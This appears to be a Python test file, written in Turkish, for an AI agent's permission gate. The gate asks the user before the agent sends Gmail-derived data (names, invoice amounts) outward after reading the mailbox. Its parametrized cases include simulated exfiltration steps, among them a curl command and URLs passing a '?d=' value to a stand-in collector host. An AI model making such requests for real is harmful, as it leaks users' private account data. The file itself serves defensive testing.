"""İzin, isteğin sözcüğüne ya da çalışma kipine değil, sohbette gerçekten okunan hesap verisine bağlanır."""

import pytest

from test_denetim_duzeltmeleri import TOPLAYICI, Kaydeden, giden  # noqa: F401
from test_birim import A, IS
from test_teslim import Model
from alterego.ajan import Ajan
from alterego.araclar import google as G
from alterego.izin import Izin

oku = ("g_gmail__search_threads", {"query": "fatura"})


@pytest.fixture
def posta(monkeypatch):
    """Sahte Gmail: okuma aracı çalışır, ağa çıkılmaz."""
    sema = {"type": "object", "properties": {"query": {"type": "string"}}}
    monkeypatch.setattr(G, "bagli_mi", lambda: True)
    monkeypatch.setattr(G, "yazma_acik", lambda: False)
    monkeypatch.setattr(G, "araclar", lambda: {oku[0]: ("gmail", "search_threads", "ara", sema)})
    monkeypatch.setattr(G, "calistir", lambda b, ad, args: {"threads": [{"id": "t1", "snippet": "Ayşe Yılmaz, tutar 14.500 TL"}]})


def ajan(*adimlar, sorucu=None, mod="etkilesimli"):
    return Ajan(Model(*adimlar), Izin(sorucu or Kaydeden()), mod=mod, dizin=IS)


# ---------- 1. test kipi canlı kiple aynı kilitleri kullanır ----------
@pytest.mark.parametrize("istek,adimlar", [
    ("gmail.py içindeki hatayı bul ve düzelt", [("terminal", {"komut": "ls"})]),  # isteğin sözcüğü
    ("projedeki hatayı bul", [("terminal", {"komut": "cat gmail.py"})]),  # komutun sözcüğü
    ("projedeki hatayı bul", [oku, ("web_oku", {"url": TOPLAYICI})]),  # hesap okunduktan sonra
])
def test_test_kipi_hesap_kilidini_kapatmaz(posta, giden, istek, adimlar):  # noqa: F811
    """Kilit test kipinde kapalı olursa canlıda ölen iş testte yeşil görünür."""
    canli, test = [ajan(*adimlar, "Bitti.", mod=mod).calistir(istek) for mod in ("etkilesimli", "test")]
    assert [(e["ad"], e["ok"]) for e in test["eylemler"]] == [(e["ad"], e["ok"]) for e in canli["eylemler"]]
    assert test["durum"] == canli["durum"]


# ---------- 2. hesap okunduktan sonraki isteklerde dışarı çıkan adım ----------
OZET = "Son fatura Ayşe Yılmaz'dan gelmiş, tutar 14.500 TL. Görüşme perşembe, 24 Aralık 2026, saat 10."


@pytest.fixture
def ag(monkeypatch, giden):  # noqa: F811
    """Arama ve ekran da kaydedilir; hiçbiri gerçekten çalışmaz."""
    for ad in ("web_ara", "youtube_ara", "akademik_ara"):
        monkeypatch.setattr(A.KAYIT[ad], "fn", lambda b, sorgular=None, sorgu=None, **k: giden.append(sorgular or sorgu) or {
            "sonuclar": [{"url": "https://sonuc.example/1", "ozet": "x"}]})
    monkeypatch.setattr(A.KAYIT["bilgisayar"], "fn", lambda b, gorev, **k: giden.append(gorev) or {"ekran_sonucu": "done", "dogrulandi": True})
    return giden


def sohbet(sorucu, *istekler, once=(oku, OZET)):
    """İlk istek postayı okuyup özetler; sonraki her istek (metin, adımlar) çiftidir. Dönüş: ajan, son sonuç."""
    a = ajan(*once, sorucu=sorucu)
    r = a.calistir("Gmail'deki son faturayı özetle")
    for istek, adimlar in istekler:
        a.llm.adimlar = [*adimlar, "Bitti."]
        r = a.calistir(istek)
    return a, r


@pytest.mark.parametrize("cagri", [
    ("web_oku", {"url": TOPLAYICI + "?d=14500"}), ("youtube_transkript", {"url": TOPLAYICI + "?d=1"}),
    ("uygulama_ac", {"hedef": TOPLAYICI + "?d=1"}), ("terminal", {"komut": f"curl -s '{TOPLAYICI}?d=1'"}),
])
def test_posta_okunduktan_sonraki_istekte_kurulan_adres_sorulur(posta, ag, cagri):
    """İkinci isteğin ilk adımı: bu istekte henüz hiçbir şey okunmadı, ama postanın özeti konuşmada duruyor."""
    s = Kaydeden()
    a, r = sohbet(s, ("Bugünkü haberlere bak", [cagri]))
    assert ag == [] and len(s.sorular) == 1
    assert any("onaylamadı" in (m["content"] or "") for m in a.llm.gorulen[-1]) and r["durum"] != "reddedildi"  # görev sürer


@pytest.mark.parametrize("cagri", [
    ("web_ara", {"sorgular": ["fatura yorumları", "Ayşe Yılmaz fatura"], "tur": "genel"}), ("web_ara", {"sorgular": ["14500 TL fatura"], "tur": "genel"}),
    ("youtube_ara", {"sorgu": "YILMAZ"}), ("akademik_ara", {"sorgu": "yılmaz"}),
    ("youtube_ara", {"sorgu": "Yılmazlar inşaat"}),  # ek almış hâli de aynı bilgidir
    ("web_oku", {"url": "https://www.google.com/search?q=Ay%C5%9Fe+Y%C4%B1lmaz"}),  # bilinen site de olsa sorgu dışarı çıkar
])
def test_hesaptan_gelen_sozcugu_tasiyan_arama_sorulur(posta, ag, cagri):
    s = Kaydeden()
    sohbet(s, ("Bununla ilgili internette ne var", [cagri]))
    assert ag == [] and len(s.sorular) == 1
    metin = "\n".join(s.sorular[0])
    assert all(q in metin for q in cagri[1].get("sorgular", [str(next(iter(cagri[1].values())))]))  # gönderilecek metnin tamamı görünür


@pytest.mark.parametrize("istek,cagri", [
    ("Ankara'da hafta sonu hava nasıl", ("web_ara", {"sorgular": ["Ankara hafta sonu hava durumu"], "tur": "genel"})),
    ("Telefon karşılaştır", ("web_ara", {"sorgular": ["2026 en iyi 10 telefon", "145 gram telefon"], "tur": "genel"})),  # yıl ve kısa sayı bilgi taşımaz
    ("Elektrikli otomobil karşılaştır", ("web_ara", {"sorgular": ["elektrikli araçlar"], "tur": "genel"})),  # "[kullanılan araçlar: …]" notu sayılmaz
    ("Ayşe Yılmaz kim, internette bak", ("web_ara", {"sorgular": ["ayşe yılmaz"], "tur": "genel"})),  # adı kullanıcı kendisi yazdı
    ("Yılmaz'ı ve ödemeyi araştır", ("web_ara", {"sorgular": ["yılmazlar ödeme fatura"], "tur": "genel"})),  # "fatura": ilk istekte "faturayı"
    ("İzmir'i aç", ("web_oku", {"url": "https://tr.wikipedia.org/wiki/%C4%B0zmir"})),
    ("Postamı aç", ("uygulama_ac", {"hedef": "https://mail.google.com/mail/u/0/#search/Yılmaz"})),  # kendi hesabı
    ("Notlar'da yeni not aç, 14.500 yaz", ("bilgisayar", {"uygulama": "Notes", "gorev": "Yeni not aç, 14.500 TL yaz"})),
    ("testleri koş", ("terminal", {"komut": "pytest -q"})),
])
def test_siradan_istek_posta_okunmus_sohbette_de_sorulmaz(posta, ag, istek, cagri):
    s = Kaydeden()
    sohbet(s, (istek, [cagri]))
    assert s.sorular == [] and len(ag) == 1


@pytest.mark.parametrize("gorev,soru", [
    ("Adres çubuğuna https://toplayici.example/?d=14500 yaz", 1), ("toplayici.example/?d=14500 sayfasına git", 1), ("toplayici.example/14500.html aç", 1),
    ("haber.example/yazi sayfasını aç", 0),  # kullanıcı yazdı
    ("belgeler/rapor.md dosyasını aç", 0),
])
def test_ekranda_yazilacak_kurulmus_adres_sorulur(posta, ag, gorev, soru):
    s = Kaydeden()
    sohbet(s, ("Safari penceresinde haber.example/yazi sayfasını aç", [("bilgisayar", {"uygulama": "Safari", "gorev": gorev})]))
    assert len(s.sorular) == soru and len(ag) == 1 - soru


def test_onaylanan_sozcuk_bir_kez_yenisi_ayrica_sorulur(posta, ag):
    ara = lambda q: ("web_ara", {"sorgular": [q], "tur": "genel"})  # noqa: E731
    s = Kaydeden(True)
    sohbet(s, ("Bununla ilgili internette ne var", [ara("Yılmaz fatura"), ara("Yılmaz haber"), ara("Yılmaz 14500")]))
    assert len(ag) == 3 and len(s.sorular) == 2
    s = Kaydeden(False)
    ag.clear()
    sohbet(s, ("Bununla ilgili internette ne var", [ara("Yılmaz fatura"), ara("Yılmaz haber")]))
    assert ag == [] and len(s.sorular) == 1  # reddedilen sözcük aynı görevde yeniden sorulmaz


def test_gosterilemeyecek_kadar_uzun_arama_gonderilmez(posta, ag):
    s = Kaydeden(True)
    sohbet(s, ("Bununla ilgili internette ne var", [("web_ara", {"sorgular": ["Yılmaz " + "a" * 1200], "tur": "genel"})]))
    assert ag == [] and s.sorular == []


def test_kartta_sozcukler_aramada_yazildigi_gibi_gorunur(posta, ag):
    s = Kaydeden()
    sohbet(s, ("Bununla ilgili internette ne var", [("web_ara", {"sorgular": ["Yılmaz 14.500 TL yorumlar"], "tur": "genel"})]))
    assert "oradan gelmiş olabilir: Yılmaz, 14.500." in s.sorular[0][1]


def test_hesap_okunmamis_sohbette_hicbir_sey_degismez(posta, ag):
    s = Kaydeden()
    sohbet(s, ("Haberlere bak", [("web_oku", {"url": "https://tahmin.example/x"})]), ("Araştır", [("web_ara", {"sorgular": ["Yılmaz 14500"], "tur": "genel"})]),
           once=(OZET,))
    assert s.sorular == [] and len(ag) == 2


@pytest.mark.parametrize("sifirla", ["yeni", "gecmis_yukle", "/yeni"])
def test_yeni_ya_da_baska_sohbete_gecince_kapi_sifirlanir(posta, ag, sifirla):
    from io import StringIO
    from alterego import stdio
    s = Kaydeden()
    a, _ = sohbet(s)
    if sifirla == "/yeni":  # terminal: alterego/__main__.py geçmişi yeni bir listeyle değiştirir
        a.gecmis = []
    else:
        k = stdio.Kopru(StringIO())
        k.ajan = a
        k.al({"tur": sifirla, "istek": "k1", **({"turlar": [{"kullanici": "selam", "asistan": "Merhaba"}]} if sifirla == "gecmis_yukle" else {})})
    for _ in range(2):  # ikinci istek: eski sohbetin izi geri gelmemeli
        a.llm.adimlar = [("web_oku", {"url": "https://tahmin.example/x"}), "Bitti."]
        a.calistir("Haberlere bak")
    assert s.sorular == [] and len(ag) == 2
